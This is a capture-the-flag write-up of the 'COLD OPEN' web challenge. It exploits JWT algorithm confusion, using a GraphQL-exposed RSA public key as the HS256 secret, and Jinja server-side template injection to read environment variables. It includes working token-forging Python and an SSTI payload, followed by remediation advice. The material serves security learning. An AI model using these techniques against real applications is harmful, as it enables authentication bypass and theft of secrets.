---
layout: default
title: "COLD OPEN — Netanix CTF Writeup"
---

# COLD OPEN — Netanix CTF Writeup

**Category:** Web Exploitation | **Target:** `https://i18c7517c8e13.chall.netanixctf.xyz`
**Environment:** Garuda Linux · Fish Shell · Python 3 · cURL

**Flag:** `NxCTF{REDACTED}`

## 2.1 Challenge Overview

The challenge description stated: "A dormant spy station. No links, no hints. Find the hidden door, forge a clearance you don't have, make it talk." The objective was to discover the hidden endpoint, investigate its authentication mechanism, forge a privileged token, and exploit server-side template rendering to retrieve the flag.

## 2.2 Initial Reconnaissance

The target was configured in Fish and the landing page was inspected:

```fish
set target "https://i18c7517c8e13.chall.netanixctf.xyz"
curl -isk "$target/"
```

The page displayed COLD OPEN and the message "STATION DORMANT · AUTHORIZED PERSONNEL ONLY." No useful navigation links were present. Further investigation identified the hidden GraphQL endpoint:

```
/graphql
```

The endpoint accepted GraphQL requests over HTTP.

## 2.3 Discovering the GraphQL API

The first query requested the station's public key:

```fish
curl -s "$target/graphql" \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ publicKey }"}'
```

The server returned an RSA public key. The supplied source code showed these relevant GraphQL operations:

- `publicKey` — returns the public verification key.
- `me` — returns the authenticated user's identity and clearance.
- `requestFieldToken` — issues a token for a field agent.
- `renderBriefing` — renders a supplied template but requires director clearance.

## 2.4 Source Code Analysis

The supplied archive contained `app.py`, `public.pem`, and `requirements.txt`. The critical `verify_token()` function accepted both RS256 and HS256 JWT algorithms:

```python
def verify_token(token):
    header = json.loads(
        base64.urlsafe_b64decode(token.split(".")[0] + "===")
    )

    alg = header.get("alg")

    if alg == "RS256":
        return jwt.decode(
            token,
            PUBLIC_PEM,
            algorithms=["RS256"]
        )

    if alg == "HS256":
        h, p, s = token.split(".")
        expected = _b64u(
            hmac.new(
                PUBLIC_PEM.encode(),
                (h + "." + p).encode(),
                hashlib.sha256
            ).digest()
        )

        if not hmac.compare_digest(expected, s):
            raise Exception("signature mismatch")

        return json.loads(
            base64.urlsafe_b64decode(p + "===")
        )

    raise Exception("unsupported alg")
```

The HS256 branch used the RSA public key as the HMAC secret. Since the public key was exposed through GraphQL, it could be used to generate a valid HS256 signature. This created a JWT algorithm-confusion vulnerability.

## 2.5 Understanding the Authorization Requirement

The `renderBriefing` resolver checked whether the authenticated user's role was `director`:

```python
if c.get("role") != "director":
    raise Exception("clearance DIRECTOR required")
```

The application also provided a self-service mutation that issued a field-agent token:

```python
def resolve_request_field_token(root, info):
    return issue("field-agent-7", "field")
```

A field-agent token was insufficient. The forged token therefore needed claims equivalent to:

```json
{
  "sub": "director",
  "role": "director"
}
```

## 2.6 Forging the Director JWT

The following Python command retrieved the public key directly from GraphQL and used it as the HMAC signing key. Running Python inside `python3 -c` also preserved the PEM key's newline characters.

```python
import json
import base64
import hmac
import hashlib
import subprocess
import sys

url = sys.argv[1] + "/graphql"

data = subprocess.check_output([
    "curl", "-s", url,
    "-H", "Content-Type: application/json",
    "-d", '{"query":"{ publicKey }"}'
])

key = json.loads(data)["data"]["publicKey"].encode()

def b64(x):
    return base64.urlsafe_b64encode(x).rstrip(b"=").decode()

header = b64(b'{"alg":"HS256","typ":"JWT"}')
payload = b64(b'{"sub":"director","role":"director"}')

message = header + "." + payload

signature = b64(
    hmac.new(
        key,
        message.encode(),
        hashlib.sha256
    ).digest()
)

print(message + "." + signature)
```

The generated token was stored in the Fish variable `$token`.

## 2.7 Verifying Director Access

The forged token was tested using the `me` query:

```fish
curl -s "$target/graphql" \
  -H "Authorization: Bearer $token" \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ me }"}'
```

The server returned:

```json
{
  "data": {
    "me": "director :: clearance=director"
  }
}
```

This confirmed that the forged JWT successfully bypassed the intended clearance restriction.

## 2.8 Discovering Server-Side Template Injection

The `renderBriefing` resolver passed the supplied template directly to Flask's `render_template_string()` function:

```python
return render_template_string(template)
```

A test expression was submitted to determine whether Jinja evaluated user-controlled template content:

```fish
curl -s "$target/graphql" \
  -H "Authorization: Bearer $token" \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ renderBriefing(template: \"{{7*7}}\") }"}'
```

The response contained `49`, confirming server-side template injection (SSTI).

## 2.9 Exploiting SSTI to Retrieve the Flag

Jinja's `lipsum` object provided access to Python globals. The following expression accessed the `os` module and retrieved the `NETANIX_FLAG` environment variable:

```jinja
{{ lipsum.__globals__.os.environ.get('NETANIX_FLAG') }}
```

Python was used to construct the GraphQL request safely, avoiding manual JSON-escaping problems:

```python
import json
import subprocess
import sys

target, token = sys.argv[1:3]

template = "{{ lipsum.__globals__.os.environ.get('NETANIX_FLAG') }}"

query = "{ renderBriefing(template: " + json.dumps(template) + " }"

body = json.dumps({
    "query": query
})

subprocess.run([
    "curl", "-s", target + "/graphql",
    "-H", "Authorization: Bearer " + token,
    "-H", "Content-Type: application/json",
    "-d", body
])
```

The server evaluated the template and returned the challenge flag.

**COLD OPEN — Final Flag**

```
NxCTF{REDACTED}
```

## 2.10 Security Analysis

COLD OPEN combined multiple weaknesses:

- **JWT algorithm confusion:** the server accepted HS256 and used the RSA public key as the HMAC secret.
- **Privilege escalation:** a forged token supplied the director role.
- **Server-side template injection:** untrusted template content was passed directly to `render_template_string()`.
- **Sensitive information disclosure:** template execution exposed environment variables containing the challenge flag.

**Recommended security measures:**

- Enforce a single expected JWT algorithm and reject unexpected algorithms.
- Use separate, securely managed keys for different signing algorithms.
- Validate token signatures and claims correctly.
- Never render untrusted user input as a server-side template.
- Use a restricted template environment when dynamic templates are necessary.
- Prevent sensitive secrets from being exposed through application environments.

---

*Companion challenge: [Cookie Jar](../cookie-jar/README.md), solved the same session.*

## Combined Conclusion (with Cookie Jar)

The two challenges demonstrated different ways that weak web application security can be exploited. Cookie Jar showed how trusting client-controlled authorization data can lead to administrative access. COLD OPEN demonstrated how incorrect JWT algorithm handling can enable privilege escalation, and how unsafe server-side template rendering can expose sensitive information.

| Challenge | Main Vulnerability | Result |
|---|---|---|
| Cookie Jar | Broken access control / client-side trust | Administrative access |
| COLD OPEN | JWT algorithm confusion | Forged director token |
| COLD OPEN | Server-side template injection | Environment variable disclosure |
